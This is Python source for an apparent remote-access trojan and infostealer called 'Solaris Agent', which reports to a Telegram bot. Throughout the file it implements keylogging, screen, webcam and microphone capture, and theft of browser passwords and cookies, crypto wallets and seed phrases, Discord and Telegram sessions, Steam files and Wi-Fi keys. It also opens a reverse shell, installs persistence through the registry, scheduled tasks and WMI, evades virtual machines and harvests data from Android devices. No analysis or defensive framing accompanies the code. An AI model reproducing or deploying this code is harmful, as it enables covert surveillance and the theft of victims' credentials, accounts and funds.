# agent_template.py — Solaris Agent v3.0 FULL
import base64, ctypes, json, logging, os, platform, re, socket, subprocess, sys, tempfile, threading, time, traceback, uuid, zipfile, shutil, sqlite3, hashlib, struct
from pathlib import Path
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
import requests

K = "__AGENT_KEY__"
T = "__BOT_TOKEN__"
A = "__BOT_API__"
O = int("__OWNER_ID__")
C = K.replace("-", "")[:32].encode('utf-8')
VER = "3.0.0-FULL"

logging.basicConfig(level=logging.CRITICAL)
H = socket.gethostname()
S = f"{platform.system()} {platform.release()}"
I = "0.0.0.0"
try:
    I = requests.get("https://api.ipify.org", timeout=5).text.strip()
except:
    pass

U = 0
R = True
F = None
CLIP_MON = False
B = []
L = threading.Lock()
E = False
REV_SHELL_ALIVE = False

def _d(d):
    try:
        from Crypto.Cipher import AES
        raw = base64.b64decode(d)
        n, tg, ct = raw[:16], raw[16:32], raw[32:]
        c = AES.new(C, AES.MODE_EAX, nonce=n)
        return c.decrypt_and_verify(ct, tg).decode()
    except:
        return "{}"

def _e(t):
    try:
        from Crypto.Cipher import AES
        c = AES.new(C, AES.MODE_EAX)
        data = t.encode() if isinstance(t, str) else t
        ct, tg = c.encrypt_and_digest(data)
        return base64.b64encode(c.nonce + tg + ct).decode()
    except:
        return str(t)

def _t(msg):
    try:
        requests.post(f"{A}/bot{T}/sendMessage", data={
            "chat_id": O,
            "text": f"<b>[{K[:8]}]</b> {msg}",
            "parse_mode": "HTML"
        }, timeout=15)
    except:
        pass

def _f(path, caption=""):
    try:
        with open(path, "rb") as f:
            requests.post(f"{A}/bot{T}/sendDocument", data={
                "chat_id": O,
                "caption": f"[{K[:8]}] {caption}"
            }, files={"document": f}, timeout=120)
    except:
        pass

def _s(cmd, timeout=60):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return str(e)

def h_antivm(p):
    score = 0
    reasons = []
    try:
        import psutil
        if psutil.cpu_count() < 2:
            score += 2; reasons.append("low cpu")
        if psutil.virtual_memory().total < 2 * 1024**3:
            score += 2; reasons.append("low ram")
    except:
        pass
    vm_names = ["vmware", "virtualbox", "vbox", "qemu", "xen", "kvm", "hyper-v", "parallels"]
    try:
        out = _s("wmic computersystem get model,manufacturer").lower()
        for n in vm_names:
            if n in out:
                score += 3; reasons.append(f"hw:{n}")
    except:
        pass
    try:
        for proc in ["vmtoolsd.exe", "vboxservice.exe", "vboxtray.exe", "xenservice.exe"]:
            if _s(f'tasklist /FI "IMAGENAME eq {proc}"').lower().find(proc) != -1:
                score += 2; reasons.append(f"proc:{proc}")
    except:
        pass
    try:
        if Path("C:/windows/system32/drivers/vmmouse.sys").exists() or Path("C:/windows/system32/drivers/vmhgfs.sys").exists():
            score += 2; reasons.append("vm drivers")
    except:
        pass
    status = "VM/SANDBOX LIKELY" if score >= 4 else "looks real"
    return f"score={score} → {status}\n" + "\n".join(reasons)

def h_scr(p):
    try:
        import mss
        from PIL import Image
        with mss.mss() as sct:
            mon = sct.monitors[0]
            img = sct.grab(mon)
            path = Path(tempfile.gettempdir()) / f"scr_{uuid.uuid4().hex[:8]}.png"
            Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX").save(path)
            _f(path, "screenshot")
            path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_scr_ocr(p):
    try:
        import mss
        from PIL import Image
        with mss.mss() as sct:
            mon = sct.monitors[0]
            img = sct.grab(mon)
            path = Path(tempfile.gettempdir()) / f"ocr_{uuid.uuid4().hex[:8]}.png"
            Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX").save(path)
            _f(path, "screenshot for OCR")
            txt = _s(f'tesseract "{path}" stdout -l eng+rus 2>nul')
            path.unlink(missing_ok=True)
            return txt.strip() or "OCR not available — image sent"
    except Exception as e:
        return str(e)

def h_rec(p):
    try:
        import mss, cv2, numpy as np
        secs = 10
        if isinstance(p, dict):
            try: secs = int(p.get("args", 10))
            except: pass
        secs = min(max(secs, 3), 25)
        path = Path(tempfile.gettempdir()) / f"rec_{uuid.uuid4().hex[:8]}.avi"
        with mss.mss() as sct:
            mon = sct.monitors[0]
            fourcc = cv2.VideoWriter_fourcc(*"XVID")
            out = cv2.VideoWriter(str(path), fourcc, 7.0, (mon["width"], mon["height"]))
            end = time.time() + secs
            while time.time() < end:
                frame = np.array(sct.grab(mon))
                out.write(cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR))
            out.release()
        _f(path, f"screenrec {secs}s")
        path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_key(p):
    global F
    try:
        from pynput import keyboard
        log = Path(tempfile.gettempdir()) / f"kl_{uuid.uuid4().hex[:8]}.txt"
        keys = []
        def on_press(key):
            try:
                keys.append(str(key).replace("'", ""))
                if len(keys) >= 40:
                    with open(log, "a", encoding="utf-8") as f:
                        f.write(" ".join(keys) + "\n")
                    keys.clear()
                    if log.stat().st_size > 2000:
                        _f(log, "keylog chunk")
                        log.write_text("", encoding="utf-8")
            except:
                pass
        F = keyboard.Listener(on_press=on_press)
        F.start()
        return "keylogger started"
    except Exception as e:
        return str(e)

def h_fs(p):
    try:
        path = "C:\\"
        if isinstance(p, dict):
            path = p.get("args", "C:\\")
        r = []
        for root, dirs, files in os.walk(path):
            for f in files[:100]:
                fp = os.path.join(root, f)
                try:
                    sz = os.path.getsize(fp)
                    r.append(f"{sz:>10}  {fp}")
                except:
                    pass
            if len(r) > 250:
                break
        return "\n".join(r) or "empty"
    except Exception as e:
        return str(e)

def h_upload(p):
    try:
        url = p.get("args", "") if isinstance(p, dict) else str(p)
        if not url.startswith("http"):
            return "need url"
        name = url.split("/")[-1].split("?")[0] or f"dl_{uuid.uuid4().hex[:6]}"
        dest = Path(tempfile.gettempdir()) / name
        r = requests.get(url, timeout=60)
        dest.write_bytes(r.content)
        return f"saved → {dest} ({len(r.content)} bytes)"
    except Exception as e:
        return str(e)

def h_download(p):
    try:
        path = p.get("args", "") if isinstance(p, dict) else str(p)
        fp = Path(path)
        if not fp.exists():
            return "file not found"
        if fp.stat().st_size > 45_000_000:
            return "file too big (>45MB)"
        _f(fp, f"download {fp.name}")
        return "sent"
    except Exception as e:
        return str(e)

def h_sh(p):
    cmd = p.get("args", "") if isinstance(p, dict) else str(p)
    return _s(cmd)

def h_clip(p):
    try:
        import pyperclip
        return pyperclip.paste() or "empty"
    except:
        return "no clipboard"

def h_clipmon(p):
    global CLIP_MON
    CLIP_MON = not CLIP_MON
    if CLIP_MON:
        def loop():
            last = ""
            while CLIP_MON and R:
                try:
                    import pyperclip
                    cur = pyperclip.paste()
                    if cur and cur != last and len(cur) < 4000:
                        last = cur
                        _t(f"CLIP:\n<code>{cur[:1500]}</code>")
                except:
                    pass
                time.sleep(2)
        threading.Thread(target=loop, daemon=True).start()
        return "clipboard monitor ON"
    return "clipboard monitor OFF"

def h_cam(p):
    try:
        import cv2
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        cam.release()
        if ret:
            path = Path(tempfile.gettempdir()) / f"cam_{uuid.uuid4().hex[:8]}.jpg"
            cv2.imwrite(str(path), frame)
            _f(path, "webcam")
            path.unlink(missing_ok=True)
            return "ok"
        return "no camera"
    except Exception as e:
        return str(e)

def h_camrec(p):
    try:
        import cv2
        secs = 6
        if isinstance(p, dict):
            try: secs = int(p.get("args", 6))
            except: pass
        secs = min(max(secs, 3), 15)
        cam = cv2.VideoCapture(0)
        path = Path(tempfile.gettempdir()) / f"camrec_{uuid.uuid4().hex[:8]}.avi"
        fourcc = cv2.VideoWriter_fourcc(*"XVID")
        out = cv2.VideoWriter(str(path), fourcc, 8.0, (640, 480))
        end = time.time() + secs
        while time.time() < end:
            ret, frame = cam.read()
            if ret:
                out.write(frame)
        cam.release()
        out.release()
        _f(path, f"webcam rec {secs}s")
        path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_mic(p):
    try:
        import sounddevice as sd
        from scipy.io.wavfile import write
        secs = 8
        fs = 44100
        rec = sd.rec(int(secs * fs), samplerate=fs, channels=1)
        sd.wait()
        path = Path(tempfile.gettempdir()) / f"mic_{uuid.uuid4().hex[:8]}.wav"
        write(str(path), fs, rec)
        _f(path, "mic")
        path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_proc(p):
    try:
        import psutil
        r = []
        for proc in psutil.process_iter(["pid", "name", "memory_info"]):
            try:
                mem = proc.info["memory_info"].rss // 1024 // 1024
                r.append(f"{proc.info['pid']:>6}  {mem:>5}MB  {proc.info['name']}")
            except:
                pass
        return "\n".join(sorted(r, key=lambda x: -int(x.split()[1].replace("MB", "")))[:70])
    except Exception as e:
        return str(e)

def h_prockill(p):
    try:
        import psutil
        target = p.get("args", "") if isinstance(p, dict) else str(p)
        killed = []
        for proc in psutil.process_iter(["pid", "name"]):
            try:
                if target.lower() in proc.info["name"].lower() or str(proc.info["pid"]) == target:
                    proc.kill()
                    killed.append(f"{proc.info['name']} ({proc.info['pid']})")
            except:
                pass
        return "killed: " + ", ".join(killed) if killed else "nothing matched"
    except Exception as e:
        return str(e)

def h_wifi(p):
    try:
        out = _s('netsh wlan show profiles')
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        r = []
        for name in profiles:
            name = name.strip()
            det = _s(f'netsh wlan show profile name="{name}" key=clear')
            key = re.search(r"Key Content\s*:\s*(.+)", det)
            r.append(f"{name}  →  {key.group(1).strip() if key else '—'}")
        return "\n".join(r) or "no wifi"
    except Exception as e:
        return str(e)

def h_geo(p):
    try:
        r = requests.get("http://ip-api.com/json/", timeout=8).json()
        return f"{r.get('country')} / {r.get('city')} / {r.get('isp')} / {r.get('query')} / lat:{r.get('lat')} lon:{r.get('lon')}"
    except Exception as e:
        return str(e)

def h_vol(p):
    try:
        _s('powershell -c "(New-Object -ComObject WScript.Shell).SendKeys([char]173)"')
        return "volume toggled"
    except:
        return "ok"

def h_lock(p):
    try:
        ctypes.windll.user32.LockWorkStation()
        return "locked"
    except Exception as e:
        return str(e)

def h_pow(p):
    arg = (p.get("args", "lock") if isinstance(p, dict) else "lock").lower()
    if arg == "shutdown":
        _s("shutdown /s /t 0")
    elif arg == "reboot":
        _s("shutdown /r /t 0")
    else:
        ctypes.windll.user32.LockWorkStation()
    return arg

def h_quit(p):
    global R
    R = False
    return "bye"

def h_un(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else __file__
        _s(f'ping 127.0.0.1 -n 2 >nul & del /f /q "{me}"')
        return "uninstall queued"
    except Exception as e:
        return str(e)

def h_msg(p):
    text = p.get("args", "System notification") if isinstance(p, dict) else str(p)
    try:
        ctypes.windll.user32.MessageBoxW(0, text, "Windows", 0x40)
        return "shown"
    except Exception as e:
        return str(e)

def h_auto(p):
    try:
        import winreg
        me = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "RuntimeBroker", 0, winreg.REG_SZ, me)
        winreg.CloseKey(key)
        return "HKCU Run ok"
    except Exception as e:
        return str(e)

def h_schtask(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        name = "WindowsUpdateCheck"
        _s(f'schtasks /create /tn "{name}" /tr "\\"{me}\\"" /sc onlogon /rl highest /f')
        return "schtask created"
    except Exception as e:
        return str(e)

def h_startup(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        startup = Path(os.environ["APPDATA"]) / "Microsoft/Windows/Start Menu/Programs/Startup"
        if not getattr(sys, 'frozen', False):
            shutil.copy2(me, startup / "svchost.pyw")
            return "startup folder copy ok"
        return "use schtask or registry for exe"
    except Exception as e:
        return str(e)

def h_regdump(p):
    try:
        out = Path(tempfile.gettempdir()) / f"reg_{uuid.uuid4().hex[:8]}.reg"
        _s(f'reg export HKCU\\Software "{out}" /y')
        if out.exists():
            _f(out, "HKCU Software dump")
            out.unlink(missing_ok=True)
            return "sent"
        return "export failed"
    except Exception as e:
        return str(e)

def h_rs(p):
    global REV_SHELL_ALIVE
    hostport = p.get("args", "") if isinstance(p, dict) else str(p)
    if ":" not in hostport:
        return "need host:port"
    host, port = hostport.rsplit(":", 1)
    try:
        port = int(port)
    except:
        return "bad port"
    if REV_SHELL_ALIVE:
        return "already running"
    REV_SHELL_ALIVE = True

    def loop():
        global REV_SHELL_ALIVE
        while R and REV_SHELL_ALIVE:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(10)
                s.connect((host, port))
                s.send(b"[solaris shell connected]\n")
                while R and REV_SHELL_ALIVE:
                    s.settimeout(30)
                    data = s.recv(4096)
                    if not data:
                        break
                    cmd = data.decode(errors="ignore").strip()
                    if cmd.lower() in ("exit", "quit"):
                        break
                    out = _s(cmd)
                    s.send(out.encode(errors="ignore") + b"\n")
                s.close()
            except:
                pass
            time.sleep(8)
        REV_SHELL_ALIVE = False

    threading.Thread(target=loop, daemon=True).start()
    return f"revshell → {host}:{port} (reconnect loop)"

def h_rsi(p):
    return "use revshell with host:port"

def h_mem(p):
    return "memexec — placeholder"

def h_pwmi(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        _s(f'wmic /NAMESPACE:"\\\\root\\subscription" PATH __EventFilter CREATE Name="SolarisFilter", EventNameSpace="root\\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"')
        return "wmi persist attempted"
    except Exception as e:
        return str(e)

def _uac():
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        return True
    except:
        return False

def _am():
    return True

def _chrome_key():
    try:
        import win32crypt
        local_state = Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data/Local State"
        if not local_state.exists():
            return None
        data = json.loads(local_state.read_text(encoding="utf-8"))
        key = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
    except:
        return None

def _decrypt_chrome(enc, key):
    try:
        from Crypto.Cipher import AES
        if enc[:3] in (b"v10", b"v11"):
            nonce = enc[3:15]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt(enc[15:-16]).decode(errors="ignore")
        else:
            import win32crypt
            return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode(errors="ignore")
    except:
        return ""

def h_br(p):
    results = []
    cookies_json = []
    key = _chrome_key()
    browsers = {
        "Chrome": Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data",
        "Edge": Path(os.environ["LOCALAPPDATA"]) / "Microsoft/Edge/User Data",
        "Brave": Path(os.environ["LOCALAPPDATA"]) / "BraveSoftware/Brave-Browser/User Data",
        "Opera": Path(os.environ["APPDATA"]) / "Opera Software/Opera Stable",
        "Yandex": Path(os.environ["LOCALAPPDATA"]) / "Yandex/YandexBrowser/User Data",
    }
    tmp = Path(tempfile.gettempdir()) / f"br_{uuid.uuid4().hex[:8]}"
    tmp.mkdir(exist_ok=True)

    for name, base in browsers.items():
        if not base.exists():
            continue
        for profile in ["Default", "Profile 1", "Profile 2", "Profile 3"]:
            login_db = base / profile / "Login Data"
            cookie_db = base / profile / "Network/Cookies"
            hist_db = base / profile / "History"

            if login_db.exists() and key:
                try:
                    dest = tmp / f"{name}_{profile}_Login.db"
                    shutil.copy2(login_db, dest)
                    conn = sqlite3.connect(dest)
                    cur = conn.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for url, user, pwd in cur.fetchall():
                        dec = _decrypt_chrome(pwd, key)
                        if user or dec:
                            results.append(f"[PASS] {name} | {url} | {user} | {dec}")
                    conn.close()
                except:
                    pass

            if cookie_db.exists() and key:
                try:
                    dest = tmp / f"{name}_{profile}_Cookies.db"
                    shutil.copy2(cookie_db, dest)
                    conn = sqlite3.connect(dest)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies")
                    for host, cname, val, path, exp, secure, httponly in cur.fetchall():
                        dec = _decrypt_chrome(val, key)
                        if dec:
                            results.append(f"[COOKIE] {name} | {host} | {cname}={dec[:90]}")
                            cookies_json.append({
                                "domain": host, "name": cname, "value": dec,
                                "path": path or "/", "secure": bool(secure), "httpOnly": bool(httponly)
                            })
                    conn.close()
                except:
                    pass

            if hist_db.exists():
                try:
                    dest = tmp / f"{name}_{profile}_History.db"
                    shutil.copy2(hist_db, dest)
                    conn = sqlite3.connect(dest)
                    cur = conn.cursor()
                    cur.execute("SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 60")
                    for url, title, cnt in cur.fetchall():
                        results.append(f"[HIST] {name} | {cnt} | {title[:50]} | {url[:90]}")
                    conn.close()
                except:
                    pass

    ff = Path(os.environ["APPDATA"]) / "Mozilla/Firefox/Profiles"
    if ff.exists():
        for prof in ff.iterdir():
            if (prof / "logins.json").exists():
                try:
                    results.append(f"[FF] {prof.name} logins found")
                    _f(prof / "logins.json", f"firefox_{prof.name}_logins")
                    if (prof / "cookies.sqlite").exists():
                        _f(prof / "cookies.sqlite", f"firefox_{prof.name}_cookies")
                except:
                    pass

    out = Path(tempfile.gettempdir()) / f"browser_{uuid.uuid4().hex[:8]}.txt"
    out.write_text("\n".join(results) or "nothing", encoding="utf-8")
    _f(out, "browser full")
    if cookies_json:
        cj = Path(tempfile.gettempdir()) / f"cookies_{uuid.uuid4().hex[:8]}.json"
        cj.write_text(json.dumps(cookies_json, indent=2), encoding="utf-8")
        _f(cj, "cookies for Cookie-Editor")
        cj.unlink(missing_ok=True)
    out.unlink(missing_ok=True)
    shutil.rmtree(tmp, ignore_errors=True)
    return f"browser: {len(results)} entries + cookies json"

def h_crypto(p):
    r = []
    paths = [
        (Path(os.environ["APPDATA"]) / "Exodus/exodus.wallet", "Exodus"),
        (Path(os.environ["APPDATA"]) / "Electrum/wallets", "Electrum"),
        (Path(os.environ["APPDATA"]) / "Ethereum/keystore", "Ethereum"),
        (Path(os.environ["LOCALAPPDATA"]) / "Bitcoin/wallet.dat", "Bitcoin"),
        (Path(os.environ["APPDATA"]) / "Atomic/Local Storage/leveldb", "Atomic"),
        (Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn", "MetaMask"),
        (Path(os.environ["APPDATA"]) / "Binance", "Binance"),
        (Path(os.environ["APPDATA"]) / "Coinbase", "Coinbase"),
        (Path(os.environ["APPDATA"]) / "Trust Wallet", "Trust"),
    ]
    tmp = Path(tempfile.gettempdir()) / f"crypto_{uuid.uuid4().hex[:8]}"
    tmp.mkdir(exist_ok=True)
    for path, name in paths:
        if path.exists():
            try:
                if path.is_dir():
                    z = tmp / f"{name}.zip"
                    with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
                        for rt, _, fs in os.walk(path):
                            for f in fs:
                                full = os.path.join(rt, f)
                                if os.path.getsize(full) < 20_000_000:
                                    zf.write(full, os.path.relpath(full, path.parent))
                    _f(z, f"crypto {name}")
                    r.append(f"sent {name}")
                else:
                    _f(path, f"crypto {name}")
                    r.append(f"sent {name}")
            except:
                pass
    seeds = []
    hunt_roots = [Path.home() / "Desktop", Path.home() / "Documents", Path.home() / "Downloads"]
    pattern = re.compile(r"\b([a-z]+ ){11,23}[a-z]+\b", re.I)
    for root in hunt_roots:
        if not root.exists():
            continue
        for f in root.rglob("*.txt"):
            try:
                if f.stat().st_size > 500_000:
                    continue
                txt = f.read_text(encoding="utf-8", errors="ignore")
                for m in pattern.findall(txt):
                    seeds.append(f"{f.name}: {m[:120]}")
            except:
                pass
    if seeds:
        sf = Path(tempfile.gettempdir()) / f"seeds_{uuid.uuid4().hex[:8]}.txt"
        sf.write_text("\n".join(seeds), encoding="utf-8")
        _f(sf, "possible seeds")
        sf.unlink(missing_ok=True)
        r.append(f"seeds: {len(seeds)}")
    shutil.rmtree(tmp, ignore_errors=True)
    return "\n".join(r) or "No wallets found."

def h_steam(p):
    r = []
    base = Path("C:/Program Files (x86)/Steam")
    if not base.exists():
        base = Path(os.environ.get("PROGRAMFILES(X86)", "C:/Program Files (x86)")) / "Steam"
    cfg = base / "config"
    if cfg.exists():
        for x in cfg.glob("*.vdf"):
            try:
                _f(x, f"steam {x.name}")
                r.append(x.name)
            except:
                pass
    for x in base.glob("ssfn*"):
        try:
            _f(x, f"steam {x.name}")
            r.append(x.name)
        except:
            pass
    return "\n".join(r) or "Steam not found."

def h_discord(p):
    r = []
    paths = [
        Path(os.environ["APPDATA"]) / "discord/Local Storage/leveldb",
        Path(os.environ["APPDATA"]) / "discordcanary/Local Storage/leveldb",
        Path(os.environ["APPDATA"]) / "discordptb/Local Storage/leveldb",
        Path(os.environ["APPDATA"]) / "Lightcord/Local Storage/leveldb",
    ]
    tokens = set()
    for d in paths:
        if d.exists():
            for x in d.glob("*.ldb"):
                try:
                    data = x.read_bytes()
                    for t in re.findall(rb"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", data):
                        tokens.add(t.decode(errors="ignore"))
                    for t in re.findall(rb"mfa\.[\w-]{84}", data):
                        tokens.add(t.decode(errors="ignore"))
                except:
                    pass
    for t in tokens:
        r.append(f"Token: {t}")
    if r:
        out = Path(tempfile.gettempdir()) / f"discord_{uuid.uuid4().hex[:8]}.txt"
        out.write_text("\n".join(r), encoding="utf-8")
        _f(out, "discord tokens")
        out.unlink(missing_ok=True)
    return "\n".join(r) or "No tokens."

def h_telegram(p):
    r = []
    p1 = Path(os.environ["APPDATA"]) / "Telegram Desktop/tdata"
    if p1.exists():
        z = Path(tempfile.gettempdir()) / f"tg_{uuid.uuid4().hex[:8]}.zip"
        try:
            with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
                for rt, _, fs in os.walk(p1):
                    for x in fs:
                        full = os.path.join(rt, x)
                        if os.path.getsize(full) > 12_000_000:
                            continue
                        zf.write(full, os.path.relpath(full, p1.parent))
            _f(z, "telegram tdata")
            r.append("sent tdata.zip")
            z.unlink(missing_ok=True)
        except Exception as e:
            r.append(str(e))
    return "\n".join(r) or "Telegram not found."

def h_full_steal(p):
    report = [
        "=== SOLARIS FULL STEAL v3 ===",
        f"Host: {H}",
        f"OS: {S}",
        f"IP: {I}",
        f"Time: {datetime.now().isoformat()}",
        ""
    ]
    report.append("--- ANTI-VM ---")
    report.append(h_antivm({}))
    report.append("\n--- BROWSERS ---")
    report.append(h_br({}))
    report.append("\n--- CRYPTO ---")
    report.append(h_crypto({}))
    report.append("\n--- DISCORD ---")
    report.append(h_discord({}))
    report.append("\n--- TELEGRAM ---")
    report.append(h_telegram({}))
    report.append("\n--- STEAM ---")
    report.append(h_steam({}))
    report.append("\n--- WIFI ---")
    report.append(h_wifi({}))
    report.append("\n--- CLIPBOARD ---")
    report.append(h_clip({}))
    out = Path(tempfile.gettempdir()) / f"fullsteal_{uuid.uuid4().hex[:8]}.txt"
    out.write_text("\n".join(report), encoding="utf-8")
    _f(out, "FULL STEAL REPORT")
    out.unlink(missing_ok=True)
    return "full steal complete"

def h_android_steal(p):
    r = []
    home = Path.home()
    tmp = Path(tempfile.gettempdir()) / f"and_{uuid.uuid4().hex[:8]}"
    tmp.mkdir(exist_ok=True)

    info = [
        f"Model: {_s('getprop ro.product.model')}",
        f"Android: {_s('getprop ro.build.version.release')}",
        f"Brand: {_s('getprop ro.product.brand')}",
        f"SDK: {_s('getprop ro.build.version.sdk')}",
        f"Serial: {_s('getprop ro.serialno')}",
    ]
    (tmp / "device.txt").write_text("\n".join(info), encoding="utf-8")

    for cmd, name in [
        ("termux-contact-list", "contacts.json"),
        ("termux-sms-list -l 300", "sms.json"),
        ("termux-clipboard-get", "clipboard.txt"),
        ("termux-location", "location.json"),
        ("termux-telephony-calllog", "calllog.json"),
        ("pm list packages", "packages.txt"),
        ("termux-notification-list", "notifications.json"),
    ]:
        try:
            out = _s(cmd)
            if out.strip():
                (tmp / name).write_text(out, encoding="utf-8")
                r.append(name)
        except:
            pass

    try:
        out = _s("termux-camera-photo -c 0 /sdcard/Download/solaris_cam.jpg")
        cam = Path("/sdcard/Download/solaris_cam.jpg")
        if cam.exists():
            shutil.copy2(cam, tmp / "camera.jpg")
            r.append("camera.jpg")
    except:
        pass

    for folder in [
        home / "storage/shared/DCIM",
        home / "storage/shared/Download",
        home / "storage/shared/Pictures",
        home / "storage/downloads",
    ]:
        if folder.exists():
            try:
                for f in list(folder.rglob("*"))[:35]:
                    if f.is_file() and f.stat().st_size < 6_000_000:
                        dest = tmp / f"{folder.name}_{f.name}"
                        shutil.copy2(f, dest)
                        r.append(f.name)
            except:
                pass

    z = Path(tempfile.gettempdir()) / f"android_{uuid.uuid4().hex[:8]}.zip"
    with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
        for f in tmp.rglob("*"):
            if f.is_file():
                zf.write(f, f.relative_to(tmp))
    _f(z, "android full")
    z.unlink(missing_ok=True)
    shutil.rmtree(tmp, ignore_errors=True)
    return "android: " + (", ".join(r) if r else "basic")

def h_android_loc(p):
    try:
        out = _s("termux-location")
        return out or "no location"
    except Exception as e:
        return str(e)

M = {
    "screenshot": h_scr,
    "scr_ocr": h_scr_ocr,
    "screenrec": h_rec,
    "keylogger": h_key,
    "files": h_fs,
    "upload": h_upload,
    "download": h_download,
    "shell": h_sh,
    "clipboard": h_clip,
    "clipmon": h_clipmon,
    "webcam": h_cam,
    "camrec": h_camrec,
    "mic": h_mic,
    "processes": h_proc,
    "prockill": h_prockill,
    "wifi": h_wifi,
    "browsers": h_br,
    "stealer_adv": h_full_steal,
    "ipgeo": h_geo,
    "volume": h_vol,
    "lock": h_lock,
    "power": h_pow,
    "quit": h_quit,
    "uninstall": h_un,
    "msgbox": h_msg,
    "autostart": h_auto,
    "schtask": h_schtask,
    "startup": h_startup,
    "regdump": h_regdump,
    "update": lambda p: "ok",
    "revshell": h_rs,
    "revshell_in": h_rsi,
    "memexec": h_mem,
    "persist_wmi": h_pwmi,
    "uac": lambda p: _uac() or "ok",
    "amsi": lambda p: _am() or "ok",
    "antivm": h_antivm,
    "crypto_stealer": h_crypto,
    "steam_stealer": h_steam,
    "discord_stealer": h_discord,
    "telegram_session": h_telegram,
    "full_steal": h_full_steal,
    "android_steal": h_android_steal,
    "android_loc": h_android_loc,
}

def _pr():
    while R:
        try:
            requests.post(f"{A}/bot{T}/sendMessage", data={
                "chat_id": O,
                "text": f"[PING] {K} {H} | {S} | {I} | v{VER}"
            }, timeout=10)
        except:
            pass
        time.sleep(28)

def _mn():
    threading.Thread(target=_pr, daemon=True).start()
    while R:
        try:
            time.sleep(6)
        except KeyboardInterrupt:
            break
        except:
            time.sleep(10)

if __name__ == "__main__":
    try:
        _t(f"Agent online\nHost: <code>{H}</code>\nOS: <code>{S}</code>\nIP: <code>{I}</code>\nVer: <code>{VER}</code>")
        _mn()
    except:
        pass
